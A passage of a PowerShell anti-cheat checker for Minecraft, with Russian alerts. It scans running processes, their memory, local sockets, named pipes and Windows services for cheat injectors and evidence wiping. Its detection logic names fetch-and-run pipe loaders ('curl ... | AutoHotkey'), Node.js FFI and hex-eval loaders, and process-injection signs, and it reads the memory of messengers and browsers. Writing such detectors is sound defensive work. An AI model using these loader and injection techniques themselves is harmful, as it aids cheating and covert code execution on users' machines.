            if ($ln -eq "conhost.exe" -or $ln -eq "openconsole.exe") { [void]$selfTreePids.Add([int]$p.ProcessId) }
        }
    }

    foreach ($p in $procs) {
        $procId = [int]$p.ProcessId
        if ($procId -eq $PID) { continue }
        $name = [string]$p.Name
        $cmd = [string]$p.CommandLine
        $exe = [string]$p.ExecutablePath
        $lowAll = ($name + " " + $exe + " " + $cmd).ToLowerInvariant()
        $lowName = $name.ToLowerInvariant()

        if ($lowName -eq "explorer.exe") { $explorerPids.Add($procId) }

        # Live CommandLine check for fileless AHK stdin (*) or curl|iwr pipe loaders & Node.js koffi/hex-eval loaders!
        if (-not $selfTreePids.Contains($procId) -and -not [string]::IsNullOrWhiteSpace($cmd)) {
            $pipeSnip = ""
            $pipeHit = [McSsChecker.LiveMemoryScanner]::DetectFilelessPipeLoader($cmd, [ref]$pipeSnip)
            if ($pipeHit -ne $null) {
                $a = New-Object McSsChecker.ForensicAlert
                $a.Source = if ([McSsChecker.LiveMemoryScanner]::IsAutoHotkeyExeName($lowName)) { "ahk" } else { "console" }
                $a.Severity = "high"
                $a.Title = ("[Бесфайловый инжект] {0} (PID {1}) запущен через пайп / stdin (*)!" -f $name, $procId)
                $a.Detail = $pipeHit
                $a.Path = if ($exe) { $exe } else { $name }
                $a.Timestamp = if ($p.CreationDate) { ([DateTime]$p.CreationDate).ToString("yyyy-MM-dd HH:mm:ss") } else { "" }
                $a.ContextLines.Add(">> " + $cmd)
                $Report.RunningToolsAlerts.Add($a)
            }
            $nSnip = ""
            $nDec = ""
            $nHit = [McSsChecker.LiveMemoryScanner]::DetectNodeKoffiLoader($cmd, [ref]$nSnip, [ref]$nDec)
            if ($nHit -ne $null) {
                $a = New-Object McSsChecker.ForensicAlert
                $a.Source = "node"
                $a.Severity = "high"
                $a.Title = ("[Node.js Инжект] {0} (PID {1}) запущен с koffi / hex-eval пейлоадом!" -f $name, $procId)
                $a.Detail = $nHit
                $a.Path = if ($exe) { $exe } else { $name }
                $a.Timestamp = if ($p.CreationDate) { ([DateTime]$p.CreationDate).ToString("yyyy-MM-dd HH:mm:ss") } else { "" }
                $a.ContextLines.Add(">> " + $cmd)
                if (-not [string]::IsNullOrEmpty($nDec)) {
                    $a.ContextLines.Add("")
                    $a.ContextLines.Add("── декодированный JS-пейлоад ──")
                    foreach ($dl in ($nDec -split "`r?`n")) { if ($dl.Length -gt 0) { $a.ContextLines.Add("   " + $dl) } }
                }
                $Report.RunningToolsAlerts.Add($a)
            }
        }

        # Collect active AutoHotkey, suspicious Node.js (koffi.node / -e eval), & non-self console hosts for live RAM inspection
        if ([McSsChecker.LiveMemoryScanner]::IsAutoHotkeyExeName($lowName)) {
            $ahkCandidates.Add($p)
        } elseif ($lowName -eq "node.exe" -and -not $selfTreePids.Contains($procId)) {
            $koffiMod = [McSsChecker.LiveMemoryScanner]::FindLoadedModuleSubstring($procId, [string[]]@("koffi.node", "ffi_bindings.node", "memoryjs.node"))
            if ($koffiMod -ne $null) {
                $a = New-Object McSsChecker.ForensicAlert
                $a.Source = "node"
                $a.Severity = "high"
                $a.Title = ("[Node.js FFI] Процесс node.exe (PID {0}) загрузил нативный инжектор {1}!" -f $procId, [System.IO.Path]::GetFileName($koffiMod))
                $a.Detail = "Активный node.exe с загруженным koffi.node / FFI-модулем — точная сигнатура Node.js-лоадера чита!"
                $a.Path = $koffiMod
                $a.Timestamp = if ($p.CreationDate) { ([DateTime]$p.CreationDate).ToString("yyyy-MM-dd HH:mm:ss") } else { "" }
                if (-not [string]::IsNullOrWhiteSpace($cmd)) { $a.ContextLines.Add(">> " + $cmd) }
                $Report.RunningToolsAlerts.Add($a)
                $nodeCandidates.Add($p)
            } elseif ($cmd -match '(?:^|\s)(?:-e|--eval)\s') {
                $nodeCandidates.Add($p)
            }
        } elseif (-not $selfTreePids.Contains($procId) -and
                  ($lowName -eq "conhost.exe" -or $lowName -eq "openconsole.exe" -or $lowName -eq "cmd.exe" -or $lowName -eq "powershell.exe" -or $lowName -eq "pwsh.exe")) {
            if ($consoleCandidates.Count -lt 6) { $consoleCandidates.Add($p) }
        }

        # Check running cheat tools / clickers / injectors
        if (-not $lowAll.Contains("mc_checker") -and -not $lowAll.Contains("enjoy.bat")) {
            foreach ($st in $suspToolPatterns) {
                if ($lowAll.Contains($st.pat)) {
                    $a = New-Object McSsChecker.ForensicAlert
                    $a.Source = "process"
                    $a.Severity = $st.sev
                    $a.Title = $st.label
                    $a.Detail = "Активный процесс PID=$procId ($name)"
                    $a.Path = if ($exe) { $exe } else { $name }
                    $a.Timestamp = if ($p.CreationDate) { ([DateTime]$p.CreationDate).ToString("yyyy-MM-dd HH:mm:ss") } else { "" }
                    $Report.RunningToolsAlerts.Add($a)
                    break
                }
            }
        }

        # Track active Python / IDLE processes for live RAM & command-line injector inspection!
        if ($lowName -eq "python.exe" -or $lowName -eq "pythonw.exe" -or $lowName -eq "py.exe" -or $lowName -eq "pyw.exe") {
            $pyCandidates.Add($p)
            $obfCmd = [McSsChecker.LiveMemoryScanner]::DetectObfuscatedPythonLoader($cmd)
            if ($obfCmd -ne $null) {
                $a = New-Object McSsChecker.ForensicAlert
                $a.Source = "python"
                $a.Severity = "high"
                $a.Title = "Запущен обфусцированный Python-инжектор ($name, PID $procId)!"
                $a.Detail = $obfCmd
                $a.Path = if ($exe) { $exe } else { $name }
                $a.Timestamp = if ($p.CreationDate) { ([DateTime]$p.CreationDate).ToString("yyyy-MM-dd HH:mm:ss") } else { "" }
                $Report.RunningToolsAlerts.Add($a)
            } elseif ($lowAll.Contains("idlelib") -or $lowAll.Contains("idle.pyw")) {
                $a = New-Object McSsChecker.ForensicAlert
                $a.Source = "python"
                $a.Severity = "high"
                $a.Title = "Запущен Python IDLE Shell ($name, PID $procId)!"
                $a.Detail = "Активное окно IDLE Shell — используется для вставки обфусцированных Python-лоадеров без EXE на диске."
                $a.Path = if ($exe) { $exe } else { $name }
                $a.Timestamp = if ($p.CreationDate) { ([DateTime]$p.CreationDate).ToString("yyyy-MM-dd HH:mm:ss") } else { "" }
                $Report.RunningToolsAlerts.Add($a)
            }
        }

        if ($ForcePid -gt 0) {
            if ($procId -eq $ForcePid) { $mcCandidates.Add($p) }
            continue
        }

        $isJava = ($lowName -eq "javaw.exe" -or $lowName -eq "java.exe")
        $looksLikeMc = $lowAll.Contains("minecraft") -or $lowAll.Contains("fabric") -or $lowAll.Contains("forge") -or
                       $lowAll.Contains("neoforge") -or $lowAll.Contains("quilt") -or $lowAll.Contains("optifine") -or
                       $lowAll.Contains("lwjgl") -or $lowAll.Contains("--gamedir") -or $lowAll.Contains("--assetsdir") -or
                       $lowAll.Contains("tlauncher") -or $lowAll.Contains("lunar") -or $lowAll.Contains("badlion") -or
                       $lowAll.Contains("feather") -or $lowAll.Contains("modrinth") -or $lowAll.Contains("prism")
        if ($isJava -and ($looksLikeMc -or [string]::IsNullOrWhiteSpace($cmd))) {
            $mcCandidates.Add($p)
        }
    }

    # Scan live RAM of any running AutoHotkey processes (catches fileless stdin AHK loaders & DllCall injectors!)
    foreach ($ahk in $ahkCandidates) {
        $ahkPid = [int]$ahk.ProcessId
        $ahkName = [string]$ahk.Name
        [McSsChecker.LiveMemoryScanner]::ScanAuxiliaryProcessRam($ahkPid, $ahkName, "ahk", $Report.RunningToolsAlerts, $Report.Timeline)
    }

    # Scan live RAM of suspicious node.exe processes (koffi.node loaded or -e / --eval inline script!)
    foreach ($nd in $nodeCandidates) {
        $ndPid = [int]$nd.ProcessId
        $ndName = [string]$nd.Name
        [McSsChecker.LiveMemoryScanner]::ScanAuxiliaryProcessRam($ndPid, $ndName, "node", $Report.RunningToolsAlerts, $Report.Timeline)
    }

    # Scan live RAM of active non-self consoles (conhost/OpenConsole/cmd/powershell) for pasted "curl ... | AutoHotkey *" commands!
    foreach ($con in $consoleCandidates) {
        $conPid = [int]$con.ProcessId
        $conName = [string]$con.Name
        [McSsChecker.LiveMemoryScanner]::ScanAuxiliaryProcessRam($conPid, $conName, "console", $Report.RunningToolsAlerts, $Report.Timeline)
    }

    # Scan live RAM of any running Python / IDLE processes (catches pasted IDLE payloads in memory!)
    foreach ($py in $pyCandidates) {
        $pyPid = [int]$py.ProcessId
        $pyName = [string]$py.Name
        [McSsChecker.LiveMemoryScanner]::ScanAuxiliaryProcessRam($pyPid, $pyName, "python", $Report.RunningToolsAlerts, $Report.Timeline)
        if ($mcCandidates.Count -gt 0 -and $pyName.ToLowerInvariant() -eq "pythonw.exe") {
            $alreadyIdle = $false
            foreach ($ex in $Report.RunningToolsAlerts) { if ($ex.Path -match "PID $pyPid" -or $ex.Title -match "PID $pyPid") { $alreadyIdle = $true; break } }
            if (-not $alreadyIdle) {
                $a = New-Object McSsChecker.ForensicAlert
                $a.Source = "python"
                $a.Severity = "medium"
                $a.Title = "Параллельно с Minecraft запущен pythonw.exe (PID $pyPid)"
                $a.Detail = "Фоновый процесс Python без консоли (характерен для IDLE Shell и скрытых лоадеров)."
                $a.Path = if ($py.ExecutablePath) { [string]$py.ExecutablePath } else { $pyName }
                $a.Timestamp = if ($py.CreationDate) { ([DateTime]$py.CreationDate).ToString("yyyy-MM-dd HH:mm:ss") } else { "" }
                $Report.RunningToolsAlerts.Add($a)
            }
        }
    }

    # Scan explorer.exe RAM (works WITHOUT Admin!) + DPS & PcaSvc svchost RAM (when Admin — survives "Очистка"!)
    # PLUS: AllocConsole() detector (GUI process spawning conhost.exe) + Window titles + Host-Process Injection RAM scan ("Inject into another process": AyuGram, Telegram, Discord, AmneziaVPN, Chrome, CapCut, NVIDIA Overlay, etc.!)
    if ($ForcePid -eq 0) {
        # 1. Enumerate all desktop window titles (catches "System Control Panel", "Where to inject?", "System Client - Advanced Minecraft Client", "IDLE Shell 3.") & collect visible GUI PIDs
        $visibleGuiPids = [McSsChecker.LiveMemoryScanner]::ScanAllWindowTitlesAndCollectGuiPids($Report.RunningToolsAlerts)
        $scannedHosts = New-Object 'System.Collections.Generic.HashSet[int]'
        [void]$scannedHosts.Add($PID)

        # 2. AllocConsole() Detector: GUI process spawning child conhost.exe / OpenConsole.exe (exact signature of System Control Panel inside AyuGram.exe / Discord.exe / Telegram.exe / etc.!)
        $guiConsoleWatch = @(
            "ayugram", "telegram", "kotatogram", "unigram", "discord", "discordptb", "discordcanary", "vesktop",
            "amneziavpn", "v2rayn", "nekoray", "nekobox", "hiddify", "spotify", "bettersoundcloud", "soundcloud",
            "yandexmusic", "capcut", "nvidia overlay", "nvidia share", "chrome", "msedge", "browser", "opera",
            "brave", "firefox", "vivaldi", "explorer", "steam", "obs64", "medal", "qbittorrent", "anydesk", "notepad"
        )
        foreach ($p in $procs) {
            $ln = ([string]$p.Name).ToLowerInvariant()
            if ($ln -eq "conhost.exe" -or $ln -eq "openconsole.exe") {
                $ppid = [int]$p.ParentProcessId
                if ($procByPid.ContainsKey($ppid)) {
                    $par = $procByPid[$ppid]
                    $parBase = [System.IO.Path]::GetFileNameWithoutExtension([string]$par.Name).ToLowerInvariant()
                    if ($guiConsoleWatch -contains $parBase) {
                        $a = New-Object McSsChecker.ForensicAlert
                        $a.Source = "hostinject"
                        $a.Severity = "high"
                        $a.Title = ("[AllocConsole / Инжект] GUI-процесс {0} (PID {1}) открыл консоль {2}!" -f $par.Name, $ppid, $p.Name)
                        $a.Detail = "Обычные GUI-приложения не порождают conhost.exe — точная сигнатура инжекта консоли System Control Panel внутрь чужого процесса!"
                        $a.Path = ("{0} (PID {1}) -> {2} (PID {3})" -f $par.Name, $ppid, $p.Name, $p.ProcessId)
                        $a.Timestamp = if ($p.CreationDate) { ([DateTime]$p.CreationDate).ToString("yyyy-MM-dd HH:mm:ss") } else { (Get-Date).ToString("yyyy-MM-dd HH:mm:ss") }
                        $Report.RunningToolsAlerts.Add($a)

                        if ($scannedHosts.Add($ppid)) {
                            [McSsChecker.LiveMemoryScanner]::ScanInjectedHostProcess($ppid, [string]$par.Name, $true, $Report.RunningToolsAlerts, $Report.Timeline)
                        }
                        if ($scannedHosts.Add([int]$p.ProcessId)) {
                            [McSsChecker.LiveMemoryScanner]::ScanInjectedHostProcess([int]$p.ProcessId, [string]$p.Name, $false, $Report.RunningToolsAlerts, $Report.Timeline)
                        }
                    }
                }
            }
        }

        # 3. Scan visible GUI host processes & popular network apps ("Inject into another process" targets!)
        $nativeNonJitHosts = @(
            "ayugram", "telegram", "kotatogram", "unigram", "amneziavpn", "nvidia overlay", "nvidia share",
            "capcut", "obs64", "qbittorrent", "anydesk", "sharex", "lightshot", "notepad"
        )
        $priorityHostNames = @(
            "ayugram", "telegram", "kotatogram", "unigram", "discord", "discordptb", "discordcanary", "vesktop",
            "amneziavpn", "v2rayn", "nekoray", "nekobox", "hiddify", "spotify", "bettersoundcloud", "capcut",
            "nvidia overlay", "nvidia share", "obs64", "medal", "steam", "anydesk", "qbittorrent"
        )
        $browserNames = @("chrome", "msedge", "browser", "opera", "brave", "firefox", "vivaldi")
        $seenBrowserCount = @{}
        $hostQueue = New-Object System.Collections.Generic.List[object]

        # Priority 1: Known messengers, VPNs, overlays, media apps (even if minimized to tray!)
        foreach ($p in $procs) {
            $hp = [int]$p.ProcessId
            if ($scannedHosts.Contains($hp)) { continue }
            $b = [System.IO.Path]::GetFileNameWithoutExtension([string]$p.Name).ToLowerInvariant()
            if ($priorityHostNames -contains $b) {
                if ($b -eq "discord" -or $b -eq "spotify" -or $b -eq "steam") {
                    # Keep main process (visible window or first 2 PIDs) to stay super fast
                    if (-not $seenBrowserCount.ContainsKey($b)) { $seenBrowserCount[$b] = 0 }
                    if (-not $visibleGuiPids.Contains($hp) -and $seenBrowserCount[$b] -ge 1) { continue }
                    $seenBrowserCount[$b] = $seenBrowserCount[$b] + 1
                }
                if ($scannedHosts.Add($hp)) { $hostQueue.Add($p) }
            }
        }
        # Priority 2: Any other visible top-level GUI window (matches the exact "Windows" tab of SystemDLC!)
        foreach ($vp in $visibleGuiPids) {
            if ($hostQueue.Count -ge 10) { break }
            if ($scannedHosts.Contains($vp) -or -not $procByPid.ContainsKey($vp)) { continue }
            $p = $procByPid[$vp]
            $b = [System.IO.Path]::GetFileNameWithoutExtension([string]$p.Name).ToLowerInvariant()
            if ($browserNames -contains $b) {
                if (-not $seenBrowserCount.ContainsKey($b)) { $seenBrowserCount[$b] = 0 }
                if ($seenBrowserCount[$b] -ge 1) { continue }
                $seenBrowserCount[$b] = $seenBrowserCount[$b] + 1
            }
            if ($scannedHosts.Add($vp)) { $hostQueue.Add($p) }
        }

        foreach ($hpObj in $hostQueue) {
            $hpPid = [int]$hpObj.ProcessId
            $hpName = [string]$hpObj.Name
            $hpBase = [System.IO.Path]::GetFileNameWithoutExtension($hpName).ToLowerInvariant()
            $chkPe = ($nativeNonJitHosts -contains $hpBase)
            [McSsChecker.LiveMemoryScanner]::ScanInjectedHostProcess($hpPid, $hpName, $chkPe, $Report.RunningToolsAlerts, $Report.Timeline)
        }

        foreach ($ep in ($explorerPids | Select-Object -First 1)) {
            [McSsChecker.LiveMemoryScanner]::ScanAuxiliaryProcessRam($ep, "explorer.exe", "explorer", $Report.WindowsTraceAlerts, $Report.Timeline)
        }
        if ($IsAdmin) {
            try {
                $dpsSvc = Get-CimInstance Win32_Service -Filter "Name='DPS'" -ErrorAction SilentlyContinue
                if ($dpsSvc -ne $null -and [int]$dpsSvc.ProcessId -gt 4) {
                    [McSsChecker.LiveMemoryScanner]::ScanAuxiliaryProcessRam([int]$dpsSvc.ProcessId, "svchost(DPS)", "dps", $Report.WindowsTraceAlerts, $Report.Timeline)
                }
                $pcaSvc = Get-CimInstance Win32_Service -Filter "Name='PcaSvc'" -ErrorAction SilentlyContinue
                if ($pcaSvc -ne $null -and [int]$pcaSvc.ProcessId -gt 4) {
                    [McSsChecker.LiveMemoryScanner]::ScanAuxiliaryProcessRam([int]$pcaSvc.ProcessId, "svchost(PcaSvc)", "pcasvc", $Report.WindowsTraceAlerts, $Report.Timeline)
                }
            } catch {}
        }
    }

    # Active Dual-Minecraft Detection (2+ simultaneous Minecraft JVM processes!)
    if ($mcCandidates.Count -ge 2) {
        $pidList = @()
        foreach ($mcItem in $mcCandidates) { $pidList += ("PID " + $mcItem.ProcessId) }
        $a = New-Object McSsChecker.ForensicAlert
        $a.Source = "dualmc"
        $a.Severity = "high"
        $a.Title = ("[Двойной майн] Запущено одновременно {0} процесса Minecraft!" -f $mcCandidates.Count)
        $a.Detail = ("Активные JVM: " + ($pidList -join ", ") + " — используется для синхронизации/подмены клиента (System Loader и аналоги).")
        $a.Path = ($pidList -join " | ")
        $a.Timestamp = (Get-Date).ToString("yyyy-MM-dd HH:mm:ss")
        $Report.AntiSsAlerts.Add($a)
    }

    if ($mcCandidates.Count -eq 0) {
        if (-not $Silent) { Write-Host "  [i] Запущенный Java-процесс Minecraft не найден." -ForegroundColor DarkGray }
        return
    }

    foreach ($mc in $mcCandidates) {
        $procId = [int]$mc.ProcessId
        $pName = [string]$mc.Name
        $pCmd = [string]$mc.CommandLine
        $dt = $null
        try {
            if ($mc.CreationDate -is [DateTime]) { $dt = [DateTime]$mc.CreationDate }
            elseif ($mc.CreationDate) { $dt = [System.Management.ManagementDateTimeConverter]::ToDateTime($mc.CreationDate) }
        } catch {}

        if (-not $Silent) {
            Write-Host ("  · сканирование памяти процесса {0} (PID {1})..." -f $pName, $procId) -ForegroundColor Gray
        }
        $scanRes = [McSsChecker.LiveMemoryScanner]::ScanProcess($procId, $pName, $pCmd, $dt)
        $Report.LiveProcesses.Add($scanRes)

        # Anti-SS timing check: was mods folder modified AFTER Minecraft started?
        if ($dt -ne $null -and -not [string]::IsNullOrWhiteSpace($scanRes.DetectedGameDir)) {
            $modsPath = Join-Path $scanRes.DetectedGameDir "mods"
            if (Test-Path -LiteralPath $modsPath -PathType Container) {
                $modsModTime = (Get-Item -LiteralPath $modsPath).LastWriteTime
                if ($modsModTime -gt $dt.AddSeconds(15)) {
                    $a = New-Object McSsChecker.ForensicAlert
                    $a.Source = "antiss"
                    $a.Severity = "high"
                    $a.Title = "Папка mods изменялась ПОСЛЕ запуска Minecraft!"
                    $a.Detail = ("Minecraft запущен в {0}, а папка mods изменена в {1}. Возможная попытка удалить чит перед проверкой!" -f $dt.ToString("HH:mm:ss"), $modsModTime.ToString("HH:mm:ss"))
                    $a.Path = $modsPath
                    $a.Timestamp = $modsModTime.ToString("yyyy-MM-dd HH:mm:ss")
                    $Report.AntiSsAlerts.Add($a)
                }
            }
        }
        # Also warn if Minecraft was restarted very recently (< 3 minutes ago)
        if ($dt -ne $null -and ((Get-Date) - $dt).TotalMinutes -lt 3) {
            $a = New-Object McSsChecker.ForensicAlert
            $a.Source = "antiss"
            $a.Severity = "low"
            $a.Title = "Minecraft запущен совсем недавно (меньше 3 минут назад)"
            $a.Detail = "Обратите внимание: игрок мог перезапустить клиент перед проверкой. Проверьте архивы логов и UserAssist."
            $a.Path = "PID $procId ($pName)"
            $a.Timestamp = $dt.ToString("yyyy-MM-dd HH:mm:ss")
            $Report.AntiSsAlerts.Add($a)
        }
    }
}

function Invoke-DualMcSyncCheck {
    param([McSsChecker.FullSsReport]$Report)

    $mcPids = New-Object 'System.Collections.Generic.HashSet[int]'
    foreach ($lp in $Report.LiveProcesses) { [void]$mcPids.Add([int]$lp.Pid) }

    # 1. Check active loopback TCP sockets (127.0.0.1 / ::1), listening ports on javaw.exe, and lingering TIME_WAIT sync connections!
    if ($mcPids.Count -gt 0) {
        try {
            $conns = @(Get-NetTCPConnection -ErrorAction Stop)
            $seenSock = New-Object 'System.Collections.Generic.HashSet[string]' ([System.StringComparer]::OrdinalIgnoreCase)
            $mcLocalPorts = New-Object 'System.Collections.Generic.HashSet[int]'
            foreach ($c in $conns) {
                if ($mcPids.Contains([int]$c.OwningProcess)) { [void]$mcLocalPorts.Add([int]$c.LocalPort) }
            }

            foreach ($c in $conns) {
                $op = [int]$c.OwningProcess
                $la = [string]$c.LocalAddress
                $ra = [string]$c.RemoteAddress
                $lp = [int]$c.LocalPort
                $rp = [int]$c.RemotePort
                $st = [string]$c.State
                $isLoopLocal = ($la -eq "127.0.0.1" -or $la -eq "::1")
                $isLoopRemote = ($ra -eq "127.0.0.1" -or $ra -eq "::1")

                if ($mcPids.Contains($op)) {
                    if ($st -eq "Established" -and ($isLoopLocal -or $isLoopRemote)) {
                        $key = "est|$op|$lp|$rp"
                        if ($seenSock.Add($key)) {
                            $peerInfo = ""
                            foreach ($pc in $conns) {
                                if ([int]$pc.LocalPort -eq $rp -and [int]$pc.RemotePort -eq $lp -and [int]$pc.OwningProcess -ne $op) {
                                    try { $pp = Get-Process -Id ([int]$pc.OwningProcess) -ErrorAction SilentlyContinue; if ($pp) { $peerInfo = "$($pp.ProcessName) (PID $($pp.Id))" } } catch {}
                                    break
                                }
                            }
                            $a = New-Object McSsChecker.ForensicAlert
                            $a.Source = "dualmc"
                            $a.Severity = "high"
                            $a.Title = ("[Синхронизация] Локальное TCP-соединение Minecraft (127.0.0.1:{0} ↔ :{1})!" -f $lp, $rp)
                            $a.Detail = if ($peerInfo) { "Процесс Minecraft (PID $op) обменивается данными по localhost с $peerInfo — признак синхронизации 2 клиентов или прокси/инжектора!" } else { "Процесс Minecraft (PID $op) держит локальный TCP-канал синхронизации/прокси на 127.0.0.1!" }
                            $a.Path = "PID $op -> 127.0.0.1:$rp"
                            $a.Timestamp = (Get-Date).ToString("yyyy-MM-dd HH:mm:ss")
                            $Report.AntiSsAlerts.Add($a)
                        }
                    }
                    elseif ($st -eq "Listen" -and $lp -gt 1024) {
                        $key = "lis|$op|$lp"
                        if ($seenSock.Add($key)) {
                            $a = New-Object McSsChecker.ForensicAlert
                            $a.Source = "dualmc"
                            $a.Severity = "medium"
                            $a.Title = ("[Сокет JVM] Minecraft слушает локальный порт {0}:{1}" -f $la, $lp)
                            $a.Detail = "Обычный клиент Minecraft не открывает LISTEN-порт (кроме LAN или моста синхронизации/веб-меню чита)."
                            $a.Path = "PID $op LISTEN $la`:$lp"
                            $a.Timestamp = (Get-Date).ToString("yyyy-MM-dd HH:mm:ss")
                            $Report.AntiSsAlerts.Add($a)
                        }
                    }
                }
                elseif (($st -eq "TimeWait" -or $st -eq "CloseWait") -and $isLoopLocal -and $isLoopRemote -and ($mcLocalPorts.Contains($lp) -or $mcLocalPorts.Contains($rp))) {
                    $key = "tw|$lp|$rp"
                    if ($seenSock.Add($key)) {
                        $a = New-Object McSsChecker.ForensicAlert
                        $a.Source = "dualmc"
                        $a.Severity = "high"
                        $a.Title = ("[Синхронизация] Недавно закрытый локальный TCP-канал Minecraft ({0})!" -f $st)
                        $a.Detail = ("В таблице TCP остался след локального соединения 127.0.0.1:{0} ↔ :{1} ({2}) — второй клиент или инжектор только что отключился!" -f $lp, $rp, $st)
                        $a.Path = "127.0.0.1:$lp <-> 127.0.0.1:$rp ($st)"
                        $a.Timestamp = (Get-Date).ToString("yyyy-MM-dd HH:mm:ss")
                        $Report.AntiSsAlerts.Add($a)
                    }
                }
            }
        } catch {}
    }

    # 2. Scan active Windows Named Pipes (\\.\pipe\) for cheat loader / dual-MC IPC bridges!
    try {
        $pipeTokens = @(
            "systemloader", "systemdlc", "sysloader", "mc_sync", "mcsync", "minecraft_sync",
            "nightdlc", "nursultan", "expensive", "celestial", "catlavan", "evaware",
            "zenithdlc", "doomsday", "slinky", "vape_", "ghostclient"
        )
        $pipes = [System.IO.Directory]::GetFiles("\\.\pipe\")
        foreach ($pp in $pipes) {
            $low = $pp.ToLowerInvariant()
            foreach ($tk in $pipeTokens) {
                if ($low.Contains($tk)) {
                    $a = New-Object McSsChecker.ForensicAlert
                    $a.Source = "dualmc"
                    $a.Severity = "high"
                    $a.Title = ("[IPC Named Pipe] Обнаружен подозрительный канал: " + [System.IO.Path]::GetFileName($pp))
                    $a.Detail = "Активный Windows Named Pipe с сигнатурой чит-лоадера / моста синхронизации."
                    $a.Path = $pp
                    $a.Timestamp = (Get-Date).ToString("yyyy-MM-dd HH:mm:ss")
                    $Report.AntiSsAlerts.Add($a)
                    break
                }
            }
        }
    } catch {}
}

function Invoke-AntiSsChecks {
    param([McSsChecker.FullSsReport]$Report)

    $osBoot = $null
    try {
        $os = Get-CimInstance Win32_OperatingSystem -ErrorAction SilentlyContinue
        if ($os -ne $null) { $osBoot = $os.LastBootUpTime }
    } catch {}

    # 1. Check critical Windows forensic services: stopped OR restarted after boot (System Loader "Очистка" signature!)
    $svcs = @(
        @{ name = "SysMain"; desc = "SysMain (Prefetch) — при остановке/перезапуске следы запуска очищаются или не пишутся." },
        @{ name = "DPS"; desc = "Служба DPS (Diagnostic Policy Service) — хранит историю закрытых EXE в памяти; перезапуск = признак «Очистки»." },
        @{ name = "PcaSvc"; desc = "Служба PcaSvc (Program Compatibility Assistant) — перезапуск сбрасывает буфер запусков." },
        @{ name = "Dnscache"; desc = "Служба Dnscache — перезапуск сбрасывает DNS-кэш посещённых чит-доменов." },
        @{ name = "EventLog"; desc = "Служба Windows EventLog — журналирование событий безопасности и системы." },
        @{ name = "DiagTrack"; desc = "Служба DiagTrack — системная телеметрия запусков." }
    )
    foreach ($s in $svcs) {
        try {
            $svcObj = Get-CimInstance Win32_Service -Filter "Name='$($s.name)'" -ErrorAction SilentlyContinue
            if ($svcObj -eq $null) { continue }
            if ($svcObj.State -ne "Running") {
                if ($s.name -eq "DiagTrack") { continue } # DiagTrack is legitimately disabled by many privacy tweakers
                $a = New-Object McSsChecker.ForensicAlert
                $a.Source = "antiss"
                $a.Severity = if ($s.name -eq "EventLog" -or $s.name -eq "DPS") { "high" } else { "medium" }
                $a.Title = "Остановлена системная служба: $($s.name) ($($svcObj.State))"
                $a.Detail = $s.desc
                $a.Path = "Service: $($s.name)"
                $a.Timestamp = (Get-Date).ToString("yyyy-MM-dd HH:mm:ss")
                $Report.AntiSsAlerts.Add($a)
            }
            elseif ($osBoot -ne $null -and [int]$svcObj.ProcessId -gt 4) {
                $sp = Get-Process -Id ([int]$svcObj.ProcessId) -ErrorAction SilentlyContinue
                if ($sp -ne $null -and $sp.StartTime -ne $null) {
                    $afterBootMin = ($sp.StartTime - $osBoot).TotalMinutes
                    $ageMin = ((Get-Date) - $sp.StartTime).TotalMinutes
                    if ($afterBootMin -gt 10 -and $ageMin -lt 120) {
                        $a = New-Object McSsChecker.ForensicAlert
                        $a.Source = "antiss"
                        $a.Severity = if ($s.name -eq "DPS" -or $s.name -eq "PcaSvc" -or $s.name -eq "SysMain" -or $s.name -eq "EventLog") { "high" } else { "medium" }
                        $a.Title = ("Служба {0} перезапускалась после загрузки ПК ({1:F0} мин назад)!" -f $s.name, $ageMin)
                        $a.Detail = ("ПК загружен в {0}, а процесс службы {1} (PID {2}) запущен в {3} — прямой признак кнопки «Очистка» / Anti-SS!" -f $osBoot.ToString("HH:mm:ss"), $s.name, $sp.Id, $sp.StartTime.ToString("HH:mm:ss"))
                        $a.Path = "Service: $($s.name) (PID $($sp.Id))"
                        $a.Timestamp = $sp.StartTime.ToString("yyyy-MM-dd HH:mm:ss")
                        $Report.AntiSsAlerts.Add($a)
                    }
                }
            }
        } catch {}
    }

    # 2. Check explorer.exe restart vs OS boot time
    try {
        $exp = Get-Process -Name "explorer" -ErrorAction SilentlyContinue | Select-Object -First 1
        if ($osBoot -ne $null -and $exp -ne $null) {
            $expStart = $exp.StartTime
            $diffMin = ($expStart - $osBoot).TotalMinutes
            $expAgeMin = ((Get-Date) - $expStart).TotalMinutes
            if ($diffMin -gt 10 -and $expAgeMin -lt 30) {
                $a = New-Object McSsChecker.ForensicAlert
                $a.Source = "antiss"
                $a.Severity = "medium"
                $a.Title = "Процесс explorer.exe недавно перезапускался!"
                $a.Detail = ("ПК загружен в {0}, а explorer.exe перезапущен в {1} ({2:F0} мин назад) — используется для сброса кэша интерфейса/следов." -f $osBoot.ToString("HH:mm:ss"), $expStart.ToString("HH:mm:ss"), $expAgeMin)
                $a.Path = "explorer.exe (PID $($exp.Id))"
                $a.Timestamp = $expStart.ToString("yyyy-MM-dd HH:mm:ss")
                $Report.AntiSsAlerts.Add($a)
            }
        }
    } catch {}

    # 3. Check Windows Defender Exclusions (cheaters often exclude cheat folders!)
    try {
        $pref = Get-MpPreference -ErrorAction SilentlyContinue
        if ($pref -ne $null -and $pref.ExclusionPath -ne $null) {
            foreach ($ex in $pref.ExclusionPath) {
                $exStr = [string]$ex
                if (-not [string]::IsNullOrWhiteSpace($exStr) -and
                    -not $exStr.StartsWith("N/A", [System.StringComparison]::OrdinalIgnoreCase) -and
                    $exStr.IndexOf("Must be an administrator", [System.StringComparison]::OrdinalIgnoreCase) -lt 0) {
                    $a = New-Object McSsChecker.ForensicAlert
                    $a.Source = "antiss"
                    $a.Severity = "medium"
                    $a.Title = "Исключение Windows Defender"
                    $a.Detail = "Папка/файл добавлены в исключения антивируса — проверьте содержимое этой папки!"
                    $a.Path = $exStr
                    $a.Timestamp = ""
                    $Report.AntiSsAlerts.Add($a)
                }
            }
        }
    } catch {}

    # 4. Windows Defender Threat Detection History (last 14 days — catches quarantined/deleted cheat cracks & injectors!)
    try {
        $threats = @(Get-MpThreatDetection -ErrorAction SilentlyContinue | Where-Object { $_.InitialDetectionTime -gt (Get-Date).AddDays(-14) } | Select-Object -First 10)
        $seenTh = New-Object 'System.Collections.Generic.HashSet[string]' ([System.StringComparer]::OrdinalIgnoreCase)
        foreach ($th in $threats) {
            $resPath = if ($th.Resources -and $th.Resources.Count -gt 0) { [string]$th.Resources[0] } else { "" }
            $k = "$($th.ThreatID)|$resPath"
            if (-not $seenTh.Add($k)) { continue }
            $a = New-Object McSsChecker.ForensicAlert
            $a.Source = "defender"
            $a.Severity = "medium"
